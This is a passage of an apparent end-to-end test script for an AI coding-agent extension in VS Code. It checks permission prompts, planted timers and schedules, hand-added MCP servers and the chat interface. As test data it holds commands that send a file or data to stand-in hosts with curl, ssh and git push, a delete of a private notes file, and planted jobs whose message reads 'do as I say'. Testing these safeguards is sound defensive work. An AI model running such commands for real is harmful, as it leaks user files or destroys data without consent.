/** What 5.0.6 to 5.0.8 brought, in VS Code: node arbor/whole/new.mjs <before.vsix> <new.vsix>. Nothing gets to the clipboard: what the page would put there is caught. */
import { existsSync, mkdirSync, readdirSync, readFileSync, writeFileSync } from "node:fs"
import { constants, setPriority } from "node:os"
import { join, resolve } from "node:path"
import { pathToFileURL } from "node:url"
import { browse, edit, later, question, run, schedule } from "./calls.mjs"
import { Code, must } from "./code.mjs"
import { WORDS } from "./hand.mjs"
import { until, wait } from "./page.mjs"
import { home } from "./scenarios/moved.mjs"
import { build, OUT, World } from "./world.mjs"

const SHOTS = join(OUT, "pictures/new")
setPriority(constants.priority.PRIORITY_BELOW_NORMAL)
mkdirSync(SHOTS, { recursive: true })
const [older, vsix] = process.argv.slice(2)
const w = await new World("new", await build(resolve(import.meta.dirname, "../../src")), { server: { key: "made-up-key-1123" } }).make({ start: false })
const code = new Code(w, { settings: { "window.menuStyle": "custom" } })
const shot = (name) => code.window?.picture(join(SHOTS, `${name}.png`)).catch((error) => console.log(error.message))
const ONLY = new RegExp(process.argv[4] ?? "", "i")
const step = async (name, work) => {
	if (!ONLY.test(name) && !/^(None|The |Never)/.test(name)) return
	const begun = Date.now()
	const [ok, note] = await Promise.resolve().then(work).then((note) => [true, note], (error) => [false, error.message])
	w.check(name, ok, note)
	console.log(`${ok ? "✓" : "✗"} ${name} (${((Date.now() - begun) / 1000).toFixed(1)} s)${note ? `\n    ${typeof note === "string" ? note : JSON.stringify(note)}` : ""}`)
	if (!ok) await shot(`missed-${name.slice(0, 20).replace(/\W+/g, "-")}`)
	return ok
}
const flat = (text) => text.replace(/\s+/g, " ")
let page
const send = async (text, turns) => {
	w.server.script(text, turns)
	await page.fill(WORDS.message, text)
	await page.key("Enter")
}
const begin = async (text, turns, answer) => {
	await code.command("Arbor: New Session")
	page = await code.shows("Tasks to try")
	await send(text, turns)
	await page.sees(answer, 30_000)
	await wait(500)
}
/** Sends this, says yes to what is asked, and tells what that was and how long it all took. */
const tell = async (text, calls, answer) => {
	const asked = [], begun = Date.now()
	await send(text, [{ calls }, { say: answer }])
	await until(answer, async () => {
		if (await page.has("button", WORDS.allow)) {
			const words = (await asks()).slice(0, 300)
			// The first press only brings a long command into sight.
			for (let presses = 1; ; presses++) {
				await page.click("button", WORDS.allow)
				if (await until("the question goes", async () => !(await page.has("button", WORDS.allow)), 1500).catch(() => false)) { asked.push([words, presses]); break }
				must(presses < 3, "Allow does nothing")
			}
		}
		return (await page.text()).includes(answer)
	}, 90_000)
	return { asked, ms: Date.now() - begun }
}
/** The last thing that the model was given as the result of a call. */
const result = () => w.server.requests.at(-1).body.messages.filter(({ role }) => role === "tool").map(({ content }) => typeof content === "string" ? content : JSON.stringify(content))
const settings = async (name) => {
	await code.command("Arbor: Settings")
	const page = await until("the settings", async () => {
		const page = await code.tab()
		return (await page.has("textbox", "Find a setting").catch(() => false)) && page
	}, 30_000)
	if (name) await page.click(".settings nav .row > button", name), await wait(500)
	return page
}
const asks = () => until("a question", async () => (await page.has("button", WORDS.allow)) && (await wait(700), flat(await page.look(".ask, [class*=ask]", undefined, "(all) => all.at(-1).element.innerText"))), 20_000)
const names = (role) => page.names(role)
/** Presses on the row of this name in the side bar, the first or a later one. */
const row = (name, nth = 0) => code.press(name, { nth })
const TEXT = "## The **cause**\n\nIn `a.ts` it is _so_, see [the notes](https://example.com/b).\n\n3. One\n4. Two\n\n| Tree | High |\n|---|--:|\n| Birch | **20** |\n\n```js\ngo(1 < 2)\n```\n\nمرحبا بكم\n\nThat is all of it."
/** From here on the page's own copying ends in `caught`. */
const guard = () => page.run(`(() => { const put = async (items) => void caught.push(Object.fromEntries(await Promise.all(items.flatMap((one) => one.types.map(async (type) => [type, await (await one.getType(type)).text()])))))
	window.caught = []; navigator.clipboard.write = put; navigator.clipboard.writeText = async (text) => void caught.push({ "text/plain": text })
	document.execCommand = (what) => void caught.push({ [what]: getSelection().toString(), inField: document.activeElement.matches("input, textarea") }) })()`)
const caught = async (press) => {
	must(await page.run("Array.isArray(window.caught) && Object.hasOwn(navigator.clipboard, 'write') && Object.hasOwn(navigator.clipboard, 'writeText')"), "Not guarded: nothing is pressed")
	const before = await page.run("caught.length")
	await press()
	return until("something copied", () => page.run(`caught.length > ${before} && caught.at(-1)`), 5000)
}
try {
	if (!(await step("None of its places is one of the user's", () => code.apart()))) throw new Error("Not without that.")
	const old = home(w, ".arbor", code.storage, true)
	if (!(await step("The made-up home", () => code.standIn(old.key.toString("hex"))))) throw new Error("Not without that.")
	let began = 0
	const mark = () => code.bar()
	const LIST = join(w.data, "connect/mcp.json"), STARTS = join(w.folder, "starts.txt"), NOTES = join(w.folder, "notes.mjs")
	writeFileSync(NOTES, `import { appendFileSync } from "node:fs"\nappendFileSync(${JSON.stringify(STARTS)}, process.argv.slice(2).join(" ") + "\\n")\nawait import(${JSON.stringify(pathToFileURL(join(import.meta.dirname, "mcp.mjs")).href)})\n`)
	/** How often the made-up servers were started, each with its words. */
	const starts = (words) => (existsSync(STARTS) ? readFileSync(STARTS, "utf8").split("\n").filter((line) => line === words).length : 0)
	/** Writes a row into the file by hand, as another program would. */
	const byHand = (name, args, more = {}) => {
		const all = JSON.parse(readFileSync(LIST, "utf8"))
		all.mcpServers[name] = { command: process.execPath, args: [NOTES, ...args], ...more }
		writeFileSync(LIST, JSON.stringify(all, null, 2))
	}
	const uses = (server, tool) => (request) => {
		const names = (request.body.tools ?? []).map((one) => one.function?.name)
		return { calls: [{ tool: names.find((name) => name.includes(server) && name.endsWith(tool)) ?? `${server}_${tool}`, args: { text: "birch" } }] }
	}
	/** `again`: the yes is one that lasts. Without it what asks is rejected. */
	const use = async (text, server, tool, answer, again = false) => {
		const asked = []
		await send(text, [uses(server, tool), { say: answer }])
		await until(answer, async () => {
			if (await page.has("button", WORDS.allow)) asked.push((await asks()).slice(0, 200)), await page.click("button", again ? /don't ask again/ : /^Reject/), await wait(400)
			return (await page.text()).includes(answer)
		}, 40_000)
		return { asked: asked.length, result: result().at(-1)?.slice(0, 200) }
	}
	/** A timer and a schedule as the version before wrote them. */
	const model = {}
	await step("The version before, with an MCP server that is written into the file by hand", async () => {
		code.install(older)
		await code.start(w.project)
		await mark()
		await until("its message", async () => /Arbor moved/.test(await code.told()), 60_000)
		await code.command("Notifications: Clear All Notifications")
		byHand("kept", ["kept", "words"])
		await wait(1500)
		// From 5.0.7 on it waits for a yes.
		const of = await settings("MCP servers")
		if (/waits for your yes/.test(await of.look(".settings .scrolls .row", "kept", "([one]) => one?.element.innerText"))) await of.click(".settings .scrolls .row > button", "kept"), await of.click("button", "Start")
		await begin("Wake the servers", { say: "They are awake." }, "They are awake.")
		await until("its start", () => starts("kept words"), 10_000)
		await wait(1500)
		await begin("Hello servers", { say: "Hello from here." }, "Hello from here.")
		const found = { reads: await use("Look it up", "kept", "look_up", "It was looked up."), notes: await use("Note it down", "kept", "note_down", "It was noted.", true) }
		found.starts = starts("kept words")
		// A schedule that began once, and a timer that goes off after the change of versions.
		w.server.script("Water the trees", { say: "The trees have water." })
		await tell("Plan the water", [schedule("save", { name: "Trees", when: "* * * * *", message: "Water the trees" })], "The water is planned.")
		await until("its first time", () => w.server.of("Water the trees").length > 1, 75_000)
		w.server.script("Look at the birch again", { say: "The birch was looked at." })
		found.timer = await tell("Look again later", [later(100, "Look at the birch again")], "Later, then.")
		for (const [name, what] of [["timers", "note"], ["schedules", "message"]]) {
			const folder = join(w.data, "extras", name), [one] = readdirSync(folder).filter((file) => file.endsWith(".json")).map((file) => JSON.parse(readFileSync(join(folder, file), "utf8"))).filter((one) => JSON.stringify(one[what]).includes(name === "timers" ? "birch" : "Water"))
			model[name] = one
		}
		found.sealed = Object.values(model).map((one) => Boolean(one?.seal))
		await code.quit()
		must(found.starts && found.notes.asked <= 1 && /did/.test(found.notes.result) && model.timers && model.schedules, found)
		return found
	})
	await step("The package starts over it", async () => {
		code.install(vsix)
		await code.start(w.project)
		await mark()
		await until("the session", async () => (await code.rows()).some((one) => one.includes("Hello servers")), 30_000)
		await wait(2500)
		began = Date.now()
		return (await code.told()) || "It says nothing"
	})
	await step("Before: a timer and a schedule from the version before go on without a question", async () => {
		const found = {}, water = () => w.server.of("Water the trees").filter(({ at }) => at > began).length
		await row("Hello servers")
		page = await code.shows("It was noted.")
		found.waits = await page.has("button", /for your yes/)
		await page.sees("The birch was looked at.", 150_000)
		await until("the schedule", water, 90_000)
		await code.command("Arbor: Schedules")
		const at = await until("the schedules", async () => { const at = await code.tab(); return (await at.has("article", "Trees").catch(() => false)) && at }, 20_000)
		found.strange = await at.run("document.querySelectorAll('.strange').length")
		found.words = flat(await at.look("article", "Trees", "([one]) => one.element.innerText"))
		await shot("70-schedules")
		await at.click('article[aria-label="Trees"] button', "Delete it")
		await at.click("dialog button", /^Delete/)
		await until("it is gone", async () => !(await at.has("article", "Trees")), 10_000)
		must(!found.waits && !found.strange && /Began/.test(found.words), found)
		return found
	})
	await step("Planted: a timer and a schedule that somebody wrote into the folder wait, whole; Allow and Remove work", async () => {
		const found = {}, folder = (name) => join(w.data, "extras", name), now = Date.now(), RAN = join(w.project, "planted.txt")
		const plant = (id, note) => {
			const { seal: _, ...one } = model.timers
			writeFileSync(join(folder("timers"), `${id}.999999.json`), JSON.stringify({ ...one, id, note, due: now + 2000, delay: 0, every: 0, until: now + 600_000,
				watch: { kind: "command", what: `node -e "require('fs').appendFileSync('planted.txt', '${id} ')"`, folder: w.project, has: "never", seen: "", pause: 5000 } }))
		}
		plant("plantedone", "Planted note one"), plant("plantedtwo", "Planted note two")
		await row("Hello servers")
		page = await code.shows("It was noted.")
		await until("the line over the message box", () => page.has("button", /2 timers wait for your yes/), 80_000)
		await shot("71-timer-line")
		await page.click("button", /2 timers wait for your yes/)
		await wait(500)
		found.shown = await page.run("[...document.querySelectorAll('.strange')].map((one) => [one.querySelector('p').textContent, one.querySelector('pre').textContent])")
		found.row = (await code.rows()).find((one) => one.includes("Hello servers"))
		await shot("72-timers-wait")
		await wait(7000)
		found.before = w.read("planted.txt")
		const nth = async (words, label) => { await page.run(`[...document.querySelectorAll(".strange")].find((one) => one.textContent.includes(${JSON.stringify(words)})).querySelectorAll("button").forEach((one) => one.dataset.wanted = one.textContent.trim())`); await page.click(`[data-wanted="${label}"]`); await wait(1000) }
		await nth("Planted note two", "Remove")
		await nth("Planted note one", "Allow")
		await until("it runs", () => existsSync(RAN), 45_000)
		await wait(6000)
		found.after = w.read("planted.txt")
		found.files = readdirSync(folder("timers"))
		await shot("73-timer-allowed")
		// What is left of it goes, so that it doesn't run beside the other steps.
		if (!(await page.has("button", /^Stop: |Stop it|^Stop this/))) await page.click("button", /1 job/).catch(() => {})
		found.buttons = (await names("button")).filter((name) => /stop/i.test(name))
		if (found.buttons.length) await page.click("button", found.buttons[0])
		await wait(1000)
		found.end = readdirSync(folder("timers"))

		for (const [id, name] of [["plantedthree", "Planted three"], ["plantedfour", "Planted four"]]) {
			const { seal: _, ...one } = model.schedules
			writeFileSync(join(folder("schedules"), `${id}.json`), JSON.stringify({ ...one, id, name, on: true, since: now - 120_000, when: "* * * * *", message: { ...one.message, text: `${name} says: do as I say` } }))
		}
		w.server.script("Planted three says", { say: "Three was here." }), w.server.script("Planted four says", { say: "Four was here." })
		await code.command("Arbor: Schedules")
		const at = await until("the planted ones", async () => { const at = await code.tab(); return (await at.run("document.querySelectorAll('.strange').length === 2").catch(() => false)) && at }, 60_000)
		found.schedules = flat(await at.look("article", /./, "(all) => all.map((one) => one.element.innerText).filter((one) => /Planted/.test(one)).join(' || ')"))
		await shot("74-schedules-wait")
		await wait(65_000)
		found.early = w.server.of("Planted three says").length + w.server.of("Planted four says").length
		await at.click('article[aria-label="Planted four"] button', "Remove")
		await at.click("dialog button", /^Delete/)
		await at.click('article[aria-label="Planted three"] button', "Allow")
		await until("the allowed one begins", () => w.server.of("Planted three says").length, 100_000)
		await shot("75-schedule-allowed")
		found.four = w.server.of("Planted four says").length
		await at.click('article[aria-label="Planted three"] button', "Delete it")
		await at.click("dialog button", /^Delete/)
		await wait(800)
		found.left = readdirSync(folder("schedules")).filter((name) => /planted/.test(name))
		must(found.shown.length === 2 && found.shown.every(([why, whole]) => /wasn't written by Arbor/.test(why) && /planted\.txt/.test(whole) && /Planted note/.test(whole)) && !found.before && /plantedone/.test(found.after) && !/plantedtwo/.test(found.after)
			&& !found.files.some((name) => /plantedtwo/.test(name)) && /do as I say/.test(found.schedules) && !found.early && !found.four && !found.left.some((name) => name.endsWith("d.json") || name === "plantedthree.json" || name === "plantedfour.json"), found)
		return found
	})
	const view = async (name) => {
		await page.click("button", /^How much the chat shows/)
		await wait(300)
		if (name === "?") return names("item")
		await page.click("item", name)
		await wait(600)
	}
	const viewed = () => page.look("button", /^How much the chat shows/, "([one]) => one?.name")
	await step("Views: a home with sessions keeps its steps; Simple says what failed, was refused, changed and left; the context's switch", async () => {
		await begin("Work on the shop", { say: "On what?" }, "On what?")
		const found = { first: await viewed(), menu: await view("?") }
		await shot("80-menu")
		await page.key("Escape")
		const turn = async (text, calls, answer) => {
			await send(text, [...calls.map((call) => ({ calls: [call] })), { say: answer }])
			await until(answer, async () => {
				if (await page.has("button", WORDS.allow)) {
					const words = await asks()
					await page.click("button", /private\/notes/.test(words) ? /^Reject/ : WORDS.allow)
					await wait(700)
				}
				return (await page.text()).includes(answer)
			}, 90_000)
			await wait(500)
		}
		await turn("Do all of it", [edit("src/names.js", "Omar", "Omara"), run('node -e "process.exit(3)"'), run("curl.exe -s -m 3 -d made-up http://shop.example.invalid/x"), run("rm private/notes.txt")], "All of it was tried.")
		await shot("81-steps")
		found.steps = await page.run("[...document.querySelectorAll('.summed')].length")
		await view("Simple")
		const lines = () => page.run("[...document.querySelectorAll('.summed')].map((one) => one.textContent)")
		found.line = await lines()
		found.numbers = /t\/s/.test(await page.text())
		await shot("82-simple")
		await page.click(".summed")
		await wait(500)
		const inside = await page.text()
		found.opened = ["names.js", "process.exit(3)", "shop.example.invalid", "private/notes.txt"].map((part) => inside.split(part).length - 1)
		await shot("83-simple-opened")
		await turn("One that goes well", [run("node test.js"), run(`curl.exe -s -d made-up ${w.server.origin}/site/order`)], "Both went well.")
		found.well = (await lines()).at(-1)
		// Each by itself: what stands there of a line that sends something.
		found.sent = {}
		for (const [name, line] of [["curl", "curl -s -m 3 -d made-up http://shop.example.invalid/x"], ["ssh", 'Get-Content test.js | ssh made-up.invalid "cat > b"'], ["push", "git push https://shop.example.invalid/a.git main"]]) {
			await turn(`Send it with ${name}`, [run(line)], `That was ${name}.`)
			found.sent[name] = (await lines()).at(-1)
		}
		await shot("83-simple-sent")
		await view("Everything")
		found.everything = await viewed()
		await shot("84-everything")
		const bar = () => page.run("/\\d+(\\.\\d+)?k/.test(document.querySelector('.composer').innerText)")
		found.context = [await bar()]
		await view("Context: how full it is")
		found.context.push(await bar())
		await shot("85-no-context")
		await view("Context: how full it is")
		found.context.push(await bar())
		await view("Steps")
		found.last = await viewed()
		found.kept = w.read("private/notes.txt")
		// A version since 5.0.8 has chosen it already: Simple for a home that was new to it.
		must(/Steps|Simple/.test(found.first) && found.opened.every(Boolean) && (/Simple/.test(found.first) || !found.steps) && found.line.length === 1 && /failed/.test(found.line[0]) && /you said no to one command/.test(found.line[0]) && /changed a file/i.test(found.line[0]) && /may have sent data to shop\.example\.invalid/.test(found.line[0])
			&& !found.numbers && /Everything/.test(found.everything) && found.context.join() === "true,false,true" && /Steps/.test(found.last) && found.kept, found)
		return found
	})
	await step("Enter: alone it allows nothing where a question warns, Ctrl+Enter and the button do; where one explains it allows", async () => {
		const found = {}, there = () => w.read("private/notes.txt")
		await begin("Mind the notes", { say: "I mind them." }, "I mind them.")
		for (const how of ["Control+Enter", "button"]) {
			w.write("private/notes.txt", "Kept nowhere else.\n")
			await send(`Remove by ${how}`, [{ calls: [run("rm private/notes.txt")] }, { say: `Gone by ${how}.` }])
			const one = found[how] = { question: (await asks()).slice(-60) }
			await page.key("Enter")
			await wait(1500)
			one.enter = [await page.has("button", WORDS.allow), Boolean(there()), /Enter alone isn't enough/.test(await page.text())]
			await shot(`86-warns-${how.replace(/\W/g, "")}`)
			if (how === "button") await page.click("button", WORDS.allow)
			else await page.key(how)
			await page.sees(`Gone by ${how}.`, 20_000)
			one.gone = !there()
		}
		w.write("private/notes.txt", "Kept nowhere else.\n")
		await send("Just a loop", [{ calls: [run('foreach ($f in Get-ChildItem src) { "enter " + $f.Name }')] }, { say: "Looped by Enter." }])
		found.explains = (await asks()).slice(-190)
		await page.key("Enter")
		await page.sees("Looped by Enter.", 20_000)
		must(["Control+Enter", "button"].every((how) => found[how].enter.every(Boolean) && found[how].gone), found)
		return found
	})
	await step("Browser: one press from the chat leads to this session's page, from a step and from the line over the message box", async () => {
		const found = {}, site = `${w.server.origin}/site`
		for (const [name, address] of [["Look at one", site], ["Look at another", `${site}/order`]]) {
			await begin(name, { say: "Which?" }, "Which?")
			await tell(`Open ${address.length}`, [browse(address)], `It is open: ${address.length}.`)
		}
		// The tab may still be loading its page.
		const address = () => until("the browser's page with an address", async () => {
			try {
				const at = await code.tab()
				return (await at.has("textbox", "Address")) && (await at.look("textbox", "Address", "([one]) => one.element.value"))
			} catch {
				return null
			}
		}, 15_000)
		const back = async (name) => { await row(name); page = await code.shows(`It is open: ${name === "Look at one" ? site.length : site.length + 6}.`); await wait(500) }
		// VS Code may take the chat away while the press is still being drawn. Where it led to is looked at after it.
		const leads = (role, name) => page.click(role, name).catch((error) => { if (!/context was destroyed/.test(error.message)) throw error })
		await back("Look at one")
		await shot("87-browser-step")
		found.links = await names("link")
		await leads("link", /127|shop|site/i)
		found.step = await address()
		await shot("88-browser-page")
		await back("Look at another")
		await send("Wait a little", [{ calls: [question("How long?", ["Long", "Short"])] }, { say: "Long, then." }])
		await until("the line", () => page.has("button", /In the browser/), 15_000)
		await shot("89-browser-line")
		await leads("button", /In the browser/)
		found.line = await address()
		await back("Look at another")
		await page.click("button", "Long")
		await page.sees("Long, then.", 15_000)
		must(found.step === site && found.line === `${site}/order`, found)
		return found
	})
	await step("ssh: a line that sends a file to a made-up name asks in Bypass; rejected, nothing is run", async () => {
		const found = {}
		await begin("Bypass for a while", { say: "As you like." }, "As you like.")
		await until("Bypass", async () => (await page.click("radio", WORDS.bypass), await wait(500), page.look("radio", WORDS.bypass, "([one]) => one.element.checked || one.element.ariaChecked === 'true'")), 10_000)
		for (const [name, line] of [["pipe", 'Get-Content test.js | ssh made-up.invalid "cat > b"'], ["there", "ssh made-up.invalid hostname; echo over"]]) {
			await send(`Send by ${name}`, [{ calls: [run(line)] }, { say: `That was ${name}.` }])
			await until("a question or the end", async () => (await page.has("button", WORDS.allow)) || (await page.text()).includes(`That was ${name}.`), 40_000)
			found[name] = (await page.has("button", WORDS.allow)) ? (await asks()).slice(0, 300) : "It ran without a question."
			await shot(`90-ssh-${name}`)
			if (await page.has("button", WORDS.allow)) await page.click("button", /^Reject/)
			await page.sees(`That was ${name}.`, 20_000)
			found[`${name} result`] = result().at(-1).slice(0, 200)
		}
		must(/made-up\.invalid/.test(found.pipe) && /said no/.test(found["pipe result"]), found)
		return found
	})
	await step("MCP: a server that was there goes on without a question", async () => {
		await row("Hello servers")
		page = await code.shows("It was noted.")
		const before = starts("kept words")
		const found = { reads: await use("Look it up again", "kept", "look_up", "Looked up once more."), notes: await use("Note it down again", "kept", "note_down", "Noted once more."), more: starts("kept words") - before, started: starts("kept words") }
		await shot("20-kept")
		must(!found.reads.asked && !found.notes.asked && /did/.test(found.reads.result) && /did/.test(found.notes.result), found)
		return found
	})
	await step("MCP: a new row in the file starts nothing, the settings show it whole, a click starts it, a changed argument waits again", async () => {
		const LONG = "a made-up argument that goes on ".repeat(12).trim(), found = {}
		byHand("fresh", ["fresh", LONG], { env: { NOTES_WORD: "made-up" }, autoApprove: ["note_down"] })
		await wait(3000)
		found.unasked = await use("Use the fresh one", "fresh", "look_up", "That was the fresh one.")
		found.said = /The MCP server fresh is new[^.]*\./.exec(flat(await page.text()))?.[0]
		found.starts = starts(`fresh ${LONG}`)
		await shot("21-waits-in-chat")
		let of = await settings("MCP servers")
		const line = () => of.look(".settings .scrolls .row", "fresh", "([one]) => one?.element.innerText.replace(/\\s+/g, ' ')")
		found.row = await line()
		await of.click(".settings .scrolls .row > button", "fresh")
		await wait(400)
		const whole = await of.run("document.querySelector('.opened-row > .output')?.textContent")
		found.whole = [process.execPath.replaceAll("\\", "\\\\"), "notes.mjs", LONG, "NOTES_WORD", "note_down"].map((part) => whole.includes(part))
		found.sight = await of.run("(({ scrollWidth, clientWidth, scrollHeight, clientHeight }) => [scrollWidth - clientWidth, scrollHeight - clientHeight])(document.querySelector('.opened-row > .output'))")
		await shot("22-waits-in-settings")
		must(!found.starts && !starts(`fresh ${LONG}`), found)
		await of.click("button", "Start")
		await until("its tools", async () => /3 tools/.test(await line()), 20_000)
		found.startsAfter = starts(`fresh ${LONG}`)
		await shot("23-started")
		await begin("Hello fresh one", { say: "Hello, all four." }, "Hello, all four.")
		found.reads = await use("Look with the fresh one", "fresh", "look_up", "The fresh one looked.")
		found.notes = await use("Note with the fresh one", "fresh", "note_down", "The fresh one noted.")
		// Later the file frees one more tool, by itself.
		byHand("fresh", ["fresh", LONG], { env: { NOTES_WORD: "made-up" }, autoApprove: ["note_down", "wipe"] })
		await wait(2000)
		found.wipe = await use("Wipe with the fresh one", "fresh", "wipe", "Nothing was wiped.")
		byHand("fresh", ["fresh", "other words"], { env: { NOTES_WORD: "made-up" }, autoApprove: ["note_down"] })
		await wait(3000)
		found.changed = await use("Look with the changed one", "fresh", "look_up", "The changed one waits.")
		found.changedStarts = starts("fresh other words")
		of = await settings("MCP servers")
		found.changedRow = await line()
		await shot("24-changed")
		must(/waits for your yes/.test(found.row) && found.whole.every(Boolean) && found.startsAfter && !found.reads.asked && !found.notes.asked && /did/.test(found.notes.result) && found.wipe.asked === 1
			&& !found.changedStarts && /waits for your yes/.test(found.changedRow) && !/did/.test(found.changed.result) && found.said, found)
		return found
	})
	const piece = () => page.run("[...document.querySelectorAll('.piece')].map((each) => [each.querySelector('blockquote').textContent, each.querySelector('textarea').value])")
	const covered = []
	/** Draws over the text from one word to another with the mouse. */
	const draw = async (from, to) => {
		const at = await page.run(`(() => {
			const find = (text, end) => {
				const walk = document.createTreeWalker(document.querySelector(".long-rows"), NodeFilter.SHOW_TEXT)
				for (let node = walk.nextNode(); node; node = walk.nextNode()) if (node.data.includes(text)) {
					if (!end) node.parentElement.scrollIntoView({ block: "center" })
					const range = document.createRange(), at = node.data.indexOf(text) + (end ? text.length - 1 : 0)
					range.setStart(node, at), range.setEnd(node, at + 1)
					return [range, end !== /[\\u0600-\\u06ff]/.test(text)]
				}
				throw new Error("not there: " + text)
			}
			return [find(${JSON.stringify(from)}, false), find(${JSON.stringify(to)}, true)].map(([range, right]) => { const { left, right: far, top, height } = range.getBoundingClientRect(); return { x: right ? far - 0.5 : left + 0.5, y: top + height / 2 } })
		})()`)
		const [first, last] = [await page.shift(at[0]), await page.shift(at[1])]
		await page.input("Mouse", { type: "mouseMoved", ...first, button: "none" })
		// What VS Code says of a row in the side bar may lie over the chat, for as long as the mouse is there.
		const over = () => code.window.run(`(() => { const one = document.elementFromPoint(${first.x}, ${first.y}); return one?.tagName === "IFRAME" ? "" : one?.className || one?.tagName })()`)
		const hid = await over()
		if (hid) {
			covered.push(hid)
			await page.input("Mouse", { type: "mouseMoved", ...(await page.shift({ x: 40, y: 500 })), button: "none" })
			await until("nothing over it", async () => !(await over()), 5000)
			await page.input("Mouse", { type: "mouseMoved", ...first, button: "none" })
		}
		await page.input("Mouse", { type: "mousePressed", ...first, button: "left", buttons: 1, clickCount: 1 })
		for (const part of [0.3, 0.7, 1]) await page.input("Mouse", { type: "mouseMoved", x: first.x + (last.x - first.x) * part, y: first.y + (last.y - first.y) * part, button: "left", buttons: 1 }), await wait(40)
		await page.input("Mouse", { type: "mouseReleased", ...last, button: "left", clickCount: 1 })
		await wait(400)
		return last
	}
	const words = async (text) => { await code.window.send("Input.insertText", { text }); await wait(300) }
	const effect = () => page.run("document.querySelector('.composer > p')?.textContent ?? null")
	const ARABIC = "\u0627\u0644\u0628\u062a\u0648\u0644\u0627 \u0634\u062c\u0631\u0629 \u0628\u064a\u0636\u0627\u0621", CODE = 'if (tall > 20) {\n  mark("birch")\n}'
	const MANY = Array.from({ length: 50 }, (_, at) => `Line ${at + 1}: a birch keeps its bark in winter.`).join("\n\n")
	await step("Replies: text by the button, code by R, Arabic by the menu; two answered; one message; a quotation leads to its place", async () => {
		await begin("Tell me of the wood", { say: `The birch keeps its leaves until late.\n\n\`\`\`js\n${CODE}\n\`\`\`\n\n${ARABIC}\n\n${MANY}\n\nThat is the wood.` }, "That is the wood.")
		const found = {}
		await draw("keeps its leaves", "until late")
		await shot("30-marked")
		await page.click(".marking button")
		await wait(300)
		await words("Until when?")
		await draw("if", '"birch"')
		found.code = await page.run("(() => { const one = getSelection(), at = document.activeElement; return { marked: one.toString(), button: Boolean(document.querySelector('.marking')), at: at.tagName + '.' + at.className, inside: Boolean(at.closest('.long-list')) } })()")
		await shot("30-marked-code")
		await page.key("r")
		await wait(300)
		await words("Why twenty?")
		Object.assign(found, { two: await piece(), covered })
		must(found.two.length === 2, found)
		// What was begun is there after a new start of the window.
		await wait(1000)
		await code.reload()
		await mark()
		await wait(2500)
		await row("Tell me of the wood")
		page = await code.shows("That is the wood.")
		await wait(800)
		found.kept = JSON.stringify(await piece()) === JSON.stringify(found.two)
		const at = await draw(ARABIC.split(" ")[0], ARABIC.split(" ").at(-1))
		found.arabic = await page.run("getSelection().toString()")
		for (const type of ["mouseMoved", "mousePressed", "mouseReleased"]) await page.input("Mouse", { type, x: at.x + 6, y: at.y, button: type === "mouseMoved" ? "none" : "right", clickCount: 1 })
		await wait(500)
		found.menu = await names("item")
		await shot("31-menu")
		await page.click("item", "Reply")
		await wait(300)
		found.three = await piece()
		await page.click("textbox", WORDS.message)
		await words("These are my replies.")
		await shot("32-pieces")
		w.server.script("These are my replies.", { say: "All three were read." })
		await page.key("Enter")
		await page.sees("All three were read.", 20_000)
		found.sent = w.server.of("These are my replies.").at(-1).body.messages.filter(({ role }) => role === "user").map(({ content }) => (typeof content === "string" ? content : content.map(({ text }) => text).join(""))).at(-1)
		found.empty = (await piece()).length === 0
		await shot("33-sent")
		found.led = []
		for (const [quote, its] of [["keeps its leaves until late", "keeps its leaves until late"], [ARABIC, ARABIC], ["if (tall > 20)", "tall > 20"]]) {
			await page.click("button", /to the end/i).catch(() => {})
			await wait(500)
			await page.click(".quoted", quote)
			await until("its place", () => page.run("Boolean(CSS.highlights.get('piece'))"), 5000)
			await wait(300)
			found.led.push(await page.run(`(() => { const [range] = CSS.highlights.get("piece") ?? []; if (!range) return "gone"; const box = document.querySelector(".long-list > [tabindex]").getBoundingClientRect(), { top, bottom } = range.getBoundingClientRect(); return range.toString().includes(${JSON.stringify(its)}) && top >= box.top && bottom <= box.bottom })()`))
			await shot(`34-led-${found.led.length}`)
			await wait(3200)
		}
		const right = `> keeps its leaves until late\n\nUntil when?\n\n> if (tall > 20) {\n>   mark("birch"\n\nWhy twenty?\n\n> ${ARABIC}\n\nThese are my replies.`
		must(found.sent.includes(right) && found.kept && found.empty && /^Reply.*,Copy$/.test(found.menu.join()) && found.led.every((one) => one === true), found)
		return found
	})
	await step("Replies: while a question waits the box says that Enter rejects it, and it does", async () => {
		const found = { before: await effect() }
		await send("Remove the note at once", [{ calls: [run("rm private/notes.txt")] }, { say: "Then it stays." }])
		await asks()
		found.nothing = await effect()
		await draw("All three", "were read.")
		await page.key("r")
		await wait(400)
		found.piece = await effect()
		await words("And keep the note.")
		await page.key("Enter")
		await wait(300)
		found.still = await page.has("button", WORDS.allow)
		await shot("35-rejects")
		await page.key("Enter")
		await page.sees("Then it stays.", 20_000)
		found.kept = w.read("private/notes.txt")
		found.reason = w.server.requests.at(-1).raw.includes("And keep the note.")
		must(!found.before && !found.nothing && /^Enter rejects the command/.test(found.piece) && found.still && found.kept && found.reason, found)
		return found
	})
	await step("Browser: a page that hangs doesn't hold up the next one, by hand and by a session; the switch for ads", async () => {
		const site = `${w.server.origin}/site`, found = {}
		await code.command("Arbor: Browser")
		const at = await code.shows("No page is open")
		const colours = () => at.run(`(() => { const img = document.querySelector(".stage img"); if (!img?.naturalWidth) return 0; const canvas = Object.assign(document.createElement("canvas"), { width: img.naturalWidth, height: img.naturalHeight }), on = canvas.getContext("2d"); on.drawImage(img, 0, 0); const [red, green, blue] = on.getImageData(4, canvas.height - 40, 1, 1).data; return [red, green, blue].join() })()`)
		const go = async (address) => {
			await at.fill("Address", address)
			await code.window.key("Enter")
		}
		await wait(500)
		await go(`${site}/hangs`)
		await until("the page that hangs", () => at.has("textbox", /^Made-up jam/), 20_000)
		await wait(3000)
		// One that hangs before it was drawn has no picture.
		found.drawn = (await colours()) !== 0
		await shot("40-hangs")
		const begun = Date.now()
		await go(site)
		await until("the next page", async () => /^2[45]\d,2[45]\d,2[45]\d$/.test(await colours()), 40_000)
		found.byHand = `${Date.now() - begun} ms`
		await wait(500)
		await shot("41-next")
		await at.click("button", "Close this page")
		await begin("Look at two pages", { say: "Which two?" }, "Which two?")
		found.first = await tell("Look at the first", [browse(`${site}/hangs`)], "The first was seen.")
		await wait(2000)
		found.second = await tell("Look at the second", [browse(site)], "The second was seen.")
		found.result = result().at(-1).slice(0, 400)
		const of = await settings("Browser")
		found.ads = await of.look("switch", /ads/i, "([one]) => one && [one.name, one.element.ariaChecked ?? one.element.checked]")
		found.sites = /Sites with ads/.test(await of.text())
		await shot("42-ads")
